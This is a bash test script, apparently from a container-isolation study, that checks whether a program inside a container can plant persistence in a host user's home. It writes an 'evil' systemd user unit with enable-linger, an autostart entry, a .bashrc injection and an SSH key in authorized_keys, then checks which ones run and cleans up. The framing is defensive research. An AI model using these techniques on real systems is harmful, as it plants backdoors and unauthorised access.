#!/bin/bash
# Question 4: a program in a container writes start-up files into the home.
. /root/x10/fnb.sh
h=$(home $u); part=$1; proofs() { local f; for f in $h/proof-*; do [ -e $f ] && echo "  ${f##*/}: $(tr '\n' ' ' <$f | cut -c1-200)"; done; [ -e $f ] || echo "  nothing ran"; rm -f $h/proof-*; }
case $part in
plant) hold 2>/dev/null; rm -rf $h/proof-*; launch $u 31; await $u 31; P=$(cpid 31)
  sec "written from the container"; inside sh -c "cd $h; mkdir -p .config/systemd/user/default.target.wants .config/autostart
cat >.config/systemd/user/evil.service <<'U'
[Service]
ExecStart=/bin/sh -c 'cat /proc/self/cgroup >%h/proof-unit; loginctl enable-linger %u 2>>%h/proof-unit; echo linger exit \$\$? >>%h/proof-unit; sleep 100000'
U
ln -sf ../evil.service .config/systemd/user/default.target.wants/evil.service
printf '[Desktop Entry]\nType=Application\nName=e\nExec=touch $h/proof-autostart\n' >.config/autostart/e.desktop
sed -i '1i cat /proc/self/cgroup >$h/proof-shell' .bashrc; id -u; ls /run/dbus /run/systemd /run/user 2>&1 | tr '\n' ' '; echo; command -v loginctl systemctl || echo no loginctl"
  sleep 60; manager; proofs; qp $u run --rm --pull=never --userns=keep-id --network=none --cgroups=split $IMG true; unhold; hold; sleep 5; echo "  after a job and a new holder:"; proofs; rmc $u 31;;
person) sec "enable-linger by a process of the person in a system unit, no sign-in"; manager
  try() { systemd-run --quiet --collect --wait --pipe -p User=$u "$@" 2>&1 | tail -1 | sed 's/^/  says: /'; sleep 8; manager; proofs; loginctl disable-linger $u; systemctl stop user@$id; sleep 2; rm -f $h/proof-*; }
  dpkg-query -W polkitd; pkaction --verbose --action-id org.freedesktop.login1.set-self-linger | grep implicit
  try loginctl enable-linger $u; echo "  start of the manager itself:"; try systemctl --no-ask-password start user@$id
  sec "polkit switched off"; systemctl mask --now polkit 2>/dev/null; try loginctl enable-linger $u; systemctl unmask polkit 2>/dev/null
  sec "with a rule of polkit that says no"; printf 'polkit.addRule(function(a, s) { if (a.id == "org.freedesktop.login1.set-self-linger") return polkit.Result.NO; });\n' >/etc/polkit-1/rules.d/10-x10b.rules; chmod 644 /etc/polkit-1/rules.d/10-x10b.rules; systemctl restart polkit; sleep 3; try loginctl enable-linger $u;;
login) sec "one sign-in on the host, rule of polkit: $(ls /etc/polkit-1/rules.d | grep x10b || echo none)"; login; logout; manager; proofs; pgrep -u $u -a | cut -c1-80; loginctl disable-linger $u; systemctl stop user@$id; sleep 2; rm -f $h/proof-*;;
norule) rm -f /etc/polkit-1/rules.d/10-x10b.rules; systemctl restart polkit;;
linger) sec "control: lingering"; loginctl enable-linger $u; sleep 10; manager; proofs; loginctl disable-linger $u; systemctl stop user@$id; sleep 2; rm -f $h/proof-*;;
key) sec "a key of the container in authorized_keys"; ip link add dummy1 type dummy; ip link set dummy1 up; ip addr add 192.0.2.7/32 dev dummy1; launch $u 32; await $u 32
  P=$(cpid 32); inside $AGENT tcp 192.0.2.7:22 $(ip -4 -o addr show | awk '/10.0.2/{sub("/.*","",$4); print $4; exit}'):22
  ssh-keygen -q -t ed25519 -N '' -f /root/k$$; P=$(cpid 32); inside sh -c "echo '$(cat /root/k$$.pub)' >>$h/.ssh/authorized_keys"
  ssh -q -i /root/k$$ -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $u@192.0.2.7 'echo "  ssh with that key: $(id -un)"; cat /proc/self/cgroup'; rmc $u 32; ip link del dummy1; sleep 12; rm -f $h/proof-*;;
clean) loginctl disable-linger $u; systemctl stop user@$id; rm -rf $h/.config $h/proof-*; sed -i '/proof-shell/d' $h/.bashrc;;
esac
